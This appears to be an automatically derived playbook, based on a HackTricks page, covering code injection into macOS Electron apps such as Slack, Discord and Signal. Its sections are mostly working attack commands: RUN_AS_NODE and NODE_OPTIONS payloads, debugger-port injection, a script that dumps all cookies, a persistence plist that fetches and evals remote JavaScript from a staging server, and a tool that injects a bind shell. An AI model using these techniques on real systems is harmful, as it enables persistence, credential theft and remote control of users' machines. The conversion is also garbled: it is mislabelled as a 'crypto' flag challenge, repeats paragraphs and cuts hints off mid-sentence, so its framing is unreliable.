# macOS Electron Applications Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B468585BBFC3074C`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

If you don't know what Electron is you can find lots of information here. But for now just know that Electron runs node.\ And node has some parameters and env variables that can be use to make it execute other code apart from the indicated file.

## Concept

If you don't know what Electron is you can find lots of information here. But for now just know that Electron runs node.\ And node has some parameters and env variables that can be use to make it execute other code apart from the indicated file.

## Objective

Reproduce the documented solution for macOS Electron Applications Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Checking Electron Fuses
- Modifying Electron Fuses
- RCE adding code to Electron Applications
- RCE adding code to Electron Applications (command 2)

## Tools

netcat, python, file, docker

## Phases

### analysis: Checking Electron Fuses

You can check these flags from an application with:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### analysis: Modifying Electron Fuses

As the docs mention, the configuration of the Electron Fuses are configured inside the Electron binary which contains somewhere the string dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX. In macOS applications this is typically in application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework You could load this file in https://hexed.it/ and search for the previous string. After this string you can see in ASCII a number "0" or "1" indicating if each fuse is disabled or enabled. Just modify

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

### exploitation: RCE adding code to Electron Applications

There could be external JS/HTML files that an Electron App is using, so an attacker could inject code in these files whose signature won't be checked and execute arbitrary code in the context of the app. {% hint style="danger" %} However, at the moment there are 2 limitations: The kTCCServiceSystemPolicyAppBundles permission is needed to modify an App, so by default this is no longer possible. The compiled asap file usually has the fuses embeddedAsarIntegrityValidation and onlyLoadAppFromAsar en

```bash
npx asar extract app.asar app-decomp
```

### exploitation: RCE adding code to Electron Applications (command 2)

There could be external JS/HTML files that an Electron App is using, so an attacker could inject code in these files whose signature won't be checked and execute arbitrary code in the context of the app. {% hint style="danger" %} However, at the moment there are 2 limitations: The kTCCServiceSystemPolicyAppBundles permission is needed to modify an App, so by default this is no longer possible. The compiled asap file usually has the fuses embeddedAsarIntegrityValidation and onlyLoadAppFromAsar en

```bash
npx asar pack app-decomp app-new.asar
```

### exploitation: RCE with `ELECTRON_RUN_AS_NODE`

According to the docs, if this env variable is set, it will start the process as a normal Node.js process. {% code overflow="wrap" %} {% hint style="danger" %} If the fuse RunAsNode is disabled the env var ELECTRON_RUN_AS_NODE will be ignored, and this won't work. {% endhint %}

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

### exploitation: Injection from the App Plist

As proposed here, you could abuse this env variable in a plist to maintain persistence:

Documented artifact:

    EnvironmentVariables
    
           ELECTRON_RUN_AS_NODE
           true
    
    Label
    com.xpnsec.hideme
    ProgramArguments
    
        /Applications/Slack.app/Contents/MacOS/Slack
        -e
        const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);
    
    RunAtLoad

### exploitation: RCE with `NODE_OPTIONS`

You can store the payload in a different file and execute it: {% code overflow="wrap" %} {% hint style="danger" %} If the fuse EnableNodeOptionsEnvironmentVariable is disabled, the app will ignore the env var NODE\_OPTIONS when launched unless the env variable ELECTRON_RUN_AS_NODE is set, which will be also ignored if the fuse RunAsNode is disabled. If you don't set ELECTRON_RUN_AS_NODE , you will find the error: Most NODE_OPTIONs are not supported in packaged apps. See documentation for more de

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

### exploitation: RCE with inspecting

According to this, if you execute an Electron application with flags such as --inspect, --inspect-brk and --remote-debugging-port, a debug port will be open so you can connect to it (for example from Chrome in chrome://inspect) and you will be able to inject code on it or even launch new processes.\ For example: {% code overflow="wrap" %} {% hint style="danger" %} If the fuse EnableNodeCliInspectArguments is disabled, the app will ignore node parameters (such as --inspect) when launched unless t

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

### exploitation: RCE with inspecting (command 2)

According to this, if you execute an Electron application with flags such as --inspect, --inspect-brk and --remote-debugging-port, a debug port will be open so you can connect to it (for example from Chrome in chrome://inspect) and you will be able to inject code on it or even launch new processes.\ For example: {% code overflow="wrap" %} {% hint style="danger" %} If the fuse EnableNodeCliInspectArguments is disabled, the app will ignore node parameters (such as --inspect) when launched unless t

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```

### exploitation: Automatic Injection

The tool electroniz3r can be easily used to find vulnerable electron applications installed and inject code on them. This tool will try to use the --inspect technique: You need to compile it yourself and can use it like this:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
